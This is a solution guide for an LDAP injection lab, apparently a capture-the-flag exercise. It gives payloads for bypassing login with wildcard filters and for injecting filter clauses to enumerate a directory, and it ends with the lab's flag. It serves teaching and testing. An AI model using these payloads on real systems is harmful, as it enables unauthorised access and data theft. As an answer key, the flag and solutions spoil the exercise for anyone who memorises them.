# Solution Guide — LDAP Injection Lab

This document contains the solution payloads for both challenges.
Use these for testing and verification purposes.

---

## Challenge 1 — Authentication Bypass

### Payload 1 - Wildcard Presence Check

| Field | Value |
|---|---|
| Username | `*` |
| Password | `*` |

**Resulting filter:**

```
(&(uid=*)(userPassword=*))
```

**Why it works:** In LDAP, `(attribute=*)` is a *presence* filter — it matches **any** entry where the attribute exists, regardless of its stored value. Since all user entries possess both `uid` and `userPassword`, the filter matches every user and the application considers the login successful.

---

### Payload 2 - Targeted User Bypass

| Field | Value |
|---|---|
| Username | `jdoe` |
| Password | `*` |

**Resulting filter:**

```
(&(uid=jdoe)(userPassword=*))
```

**Why it works:** The password field uses the `*` wildcard, which is a presence filter matching **any** value. This allows logging in as a **specific user** (`jdoe`) without knowing their password.

---

### Payload 3 - Wildcard Prefix Bypass

| Field | Value |
|---|---|
| Username | `a*` |
| Password | `*` |

**Resulting filter:**

```
(&(uid=a*)(userPassword=*))
```

**Why it works:** `(uid=a*)` is a substring filter that matches any UID starting with `a`. Combined with the presence filter on `userPassword`, this logs in as the first user whose UID starts with "a" (e.g. `asmith` → Alice Smith) — without knowing any credentials at all.

---

## Challenge 2 — Information Disclosure / Data Exfiltration

### Payload 1 - Wildcard Enumeration

| Field | Value |
|---|---|
| Search | `*` |

**Resulting filter:**

```
(&(cn=*)(objectClass=inetOrgPerson))
```

**Why it works:** `(cn=*)` is a presence filter that matches every entry with a `cn` attribute. This dumps the **entire** user directory, including the `svc-backup` service account whose `description` field contains the FLAG.

---

### Payload 2 - Targeted Filter Injection

| Field | Value |
|---|---|
| Search | `*)(description=FLAG*` |

**Resulting filter:**

```
(&(cn=*)(description=FLAG*)(objectClass=inetOrgPerson))
```

**Why it works:** Closing the `cn` condition with `)` and injecting `(description=FLAG*` adds a third condition to the AND expression. This narrows results to **only** entries whose `description` starts with `FLAG`, directly revealing the flag-bearing account.

---

### Payload 3 - Service Account Discovery

| Field | Value |
|---|---|
| Search | `*Service*` |

**Resulting filter:**

```
(&(cn=*Service*)(objectClass=inetOrgPerson))
```

**Why it works:** Uses LDAP substring wildcards to search for entries containing "Service" in their name, uncovering the `Backup Service` account. Normal users would not know this account exists.

---

## The Flag

```
FLAG{ld4p_1nj3ct10n_d4t4_3xf1l_2025}
```

Located in the `description` attribute of `uid=svc-backup,ou=users,dc=vulnlab,dc=local`.
